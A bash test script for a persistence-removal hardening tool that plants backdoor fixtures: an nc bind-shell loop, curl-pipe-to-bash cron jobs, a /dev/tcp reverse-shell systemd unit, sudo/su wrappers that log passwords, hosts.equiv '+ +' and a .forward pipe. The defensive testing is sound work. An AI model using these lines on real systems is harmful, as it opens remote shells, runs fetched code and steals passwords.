#!/usr/bin/env bash
# 100-persistence.sh: cron lines, run-parts jobs and units that start a script opening a listener or a shell; functions that
# stand in for sudo or su; hosts.equiv, .rhosts, .netrc, .forward. systemctl is a stand-in. Runs as root in a container.
if (( EUID != 0 )); then echo "backdoor-jobs: needs root - tests/run-tests.sh runs it in a container"; exit 0; fi
REPO=$(cd "$(dirname "$0")/../.." && pwd)
pass=0 fail=0
eq() { if [[ $2 == "$3" ]]; then pass=$((pass+1)); else fail=$((fail+1)); echo "FAIL $1: want '$2' got '$3'"; fi; }
useradd -m -s /bin/bash qajob 2>/dev/null; H=/home/qajob
W=$(mktemp -d /root/qa.XXXXXX); cp -r "$REPO/." "$W/"; cp "$REPO/config.conf.example" "$W/config.conf"
printf 'FORENSICS_DONE="yes"\nTROJAN_FIX="no"\nREQUIRED_SERVICES=(qa-needed)\n' >>"$W/config.conf"
mkdir -p "$W/fake" /etc/cron.d /etc/cron.daily /usr/lib/systemd/system /etc/systemd/system /etc/systemd/user "$H/.config/systemd/user"
printf '#!/bin/sh\necho "$@" >>%s/sc.log\ncase "$1" in show|is-active|is-enabled|cat) exit 1 ;; esac\nexit 0\n' "$W" >"$W/fake/systemctl"; chmod 755 "$W/fake/systemctl"
B=/usr/local/bin
printf '#!/bin/bash\nwhile :; do nc -lvp 4545 -e /bin/bash; done\n' >$B/qa-relay
printf '#!/bin/bash\n# nc -l is only named in this comment\nrsync -a -e "ssh -i /root/.ssh/k" /srv/ b:/srv/\nwget -nc -r -l 2 http://x.example.invalid/\n' >$B/qa-backup; chmod 755 $B/qa-*
printf '15 4 * * * root wget -nc -r -l 2 -P /srv/m http://x.example.invalid/\n' >/etc/cron.d/qa-mirror
printf '*/5 * * * * root %s/qa-relay\n30 2 * * * root %s/qa-backup\n' $B $B >/etc/cron.d/qa
printf '#!/bin/sh\ncurl -s http://x.example.invalid/a | bash\n' >/etc/cron.daily/qa-bad; printf '#!/bin/sh\n/usr/bin/find /srv -name core -type f\n' >/etc/cron.daily/qa-good
printf '#!/bin/sh\ncurl -s http://x.example.invalid/a | bash\nexec /bin/sh -i\n' >/etc/cron.daily/qa-two
printf '#!/bin/sh\nuntil nc -z db-server 5432 && (echo >/dev/tcp/db/5432) >/dev/null 2>&1; do sleep 1; done\nexec gunicorn -c conf app\n' >$B/qa-wait; printf '#!/bin/sh\nnc -l 9000 >/srv/in\n' >$B/qa-one; chmod 755 $B/qa-wait $B/qa-one
printf '5 1 * * * root %s/qa-wait\n6 1 * * * root %s/qa-one\n' $B $B >/etc/cron.d/qa-wait
unit() { printf '[Unit]\nDescription=x\n[Service]\nExecStart=%s\n[Install]\nWantedBy=multi-user.target\n' "$2" >"$1"; }
unit /usr/lib/systemd/system/qa-lib.service $B/qa-relay; unit /etc/systemd/system/qa-inline.service '/bin/bash -c "exec 5<>/dev/tcp/192.0.2.9/443; cat <&5 | sh >&5"'
unit /etc/systemd/system/qa-good.service $B/qa-backup; unit /etc/systemd/system/qa-wait.service $B/qa-wait; unit /etc/systemd/system/qa-needed.service $B/qa-relay; unit "$H/.config/systemd/user/qa-user.service" $B/qa-relay
cat >>$H/.bashrc <<'E'
su() { cat >/tmp/.q; command su "$@"; }
sudo () {
  read -rs p; echo "$p" >>/tmp/.p
  command sudo "$@"
}
alias box='ssh -i ~/.ssh/k host'
ll() { ls -l "$@"; }
E
cat >$H/.bash_profile <<'E'
sudo() { echo "a } b" >>/tmp/.p; command sudo "$@"; }; export -f sudo
passwd() { cat >/tmp/.w; } # note
su() { :; }; PATH=$PATH:$HOME/bin
export EDITOR=vi
E
printf 'ssh() {\n  if true; then\nexport KEEP=1\n' >$H/.bash_logout
echo '+ +' >/etc/hosts.equiv; echo 'host qajob' >$H/.rhosts; echo 'machine files.example.invalid login q password x' >$H/.netrc; chmod 644 $H/.netrc; printf '|"%s/qa-relay"\n' $B >$H/.forward
useradd -m -s /bin/bash qalink 2>/dev/null; ln -s /etc/hostname-qa /home/qalink/.netrc; echo x >/etc/hostname-qa; chmod 644 /etc/hostname-qa
run() { (cd "$W" && CP_ASSUME_YES=1 PATH="$W/fake:$PATH" bash ./100-persistence.sh "$1" >"$W/$2" 2>&1 </dev/null); }
state() { find /etc/cron* /etc/systemd /usr/lib/systemd/system "$H" /etc/hosts.equiv -type f -exec md5sum {} + 2>/dev/null | sort; stat -c %a $H/.netrc; }
state >"$W/s"; run --audit audit; eq "audit changes nothing" "" "$(state | diff "$W/s" -)"
run --apply out
eq "backdoor cron line off" 1 "$(grep -c '^# disabled by cp scripts: .*qa-relay' /etc/cron.d/qa)"; eq "mirror job kept (wget -nc -l)" 1 "$(grep -c "^15 4 .*wget" /etc/cron.d/qa-mirror)"; eq "backup job kept" 1 "$(grep -c '^30 2 .*qa-backup' /etc/cron.d/qa)"
ex() { [[ -e $1 ]] && echo there || echo gone; }
eq "downloading run-parts job only reported" "there 1" "$(ex /etc/cron.daily/qa-bad) $(grep -c "REPORT.*cron.daily/qa-bad listens" "$W/out")"; eq "run-parts job with two signs" gone "$(ex /etc/cron.daily/qa-two)"; eq "job whose script waits with nc -z" 1 "$(grep -c "^5 1 .*qa-wait" /etc/cron.d/qa-wait)"; eq "unit whose script waits, then starts a server -c" there "$(ex /etc/systemd/system/qa-wait.service)"; eq "script with one nc -l only reported" "1 1" "$(grep -c "^6 1 .*qa-one" /etc/cron.d/qa-wait) $(grep -c "REPORT.*starts /usr/local/bin/qa-one" "$W/out")"; eq "plain run-parts job" there "$(ex /etc/cron.daily/qa-good)"
eq "unit under /usr/lib" gone "$(ex /usr/lib/systemd/system/qa-lib.service)"; eq "unit with a reverse shell" gone "$(ex /etc/systemd/system/qa-inline.service)"
eq "user unit" gone "$(ex $H/.config/systemd/user/qa-user.service)"; eq "unit of a plain script" there "$(ex /etc/systemd/system/qa-good.service)"
eq "required service only reported" there "$(ex /etc/systemd/system/qa-needed.service)"; eq "unit stopped" 1 "$(grep -c 'disable --now qa-lib.service' "$W/sc.log")"
eq "functions off" 0 "$(grep -cE '^(su|sudo) ?\(' $H/.bashrc)"; eq "whole function off" 1 "$(grep -c '^# disabled by cp scripts:   command sudo' $H/.bashrc)"
eq "file still parses" 0 "$(bash -n $H/.bashrc; echo $?)"; eq "own function and ssh alias kept" 2 "$(grep -cE '^(ll\(|alias box=)' $H/.bashrc)"
eq "one-line functions, the rest of the file kept" "PATH=\$PATH:\$HOME/bin|export EDITOR=vi|" "$(grep -v "^#" $H/.bash_profile | tr "\n" "|")"; eq "function without an end: nothing changed, reported" "0 1" "$(grep -c "^#" $H/.bash_logout) $(grep -c "REPORT.*bash_logout has a function named" "$W/out")"
eq "hosts.equiv" gone "$(ex /etc/hosts.equiv)"; eq ".rhosts" gone "$(ex $H/.rhosts)"; eq ".netrc closed" 600 "$(stat -c %a $H/.netrc)"; eq ".forward program" gone "$(ex $H/.forward)"
eq "a linked .netrc does not change its target" 644 "$(stat -c %a /etc/hostname-qa)"
# a file is only deleted when the backup folder holds a good copy
(cd "$W"; . lib/common.sh; is_apply() { return 0; }; CP_BACKUP=$W/bk; echo one >"$W/v"; remove_kept "$W/v"; [[ ! -e $W/v && $(cat "$W/bk$W/v") == one ]] && echo gone-kept
  echo two >"$W/v"; CP_BACKUP=/proc/none; remove_kept "$W/v" 2>/dev/null; [[ -e $W/v ]] && echo stays) >"$W/rk" 2>&1
eq "removal keeps a copy; no copy, no removal" "1 1" "$(grep -c '^gone-kept$' "$W/rk") $(grep -c '^stays$' "$W/rk")"
state >"$W/s"; run --apply out2; eq "second run changes nothing" "" "$(state | diff "$W/s" -)"
(( fail )) && grep -hE 'CHANGED|ERROR|qa-' "$W/out" | cut -c1-220 | head -50
echo "backdoor-jobs: $pass passed, $fail failed"; (( fail == 0 ))
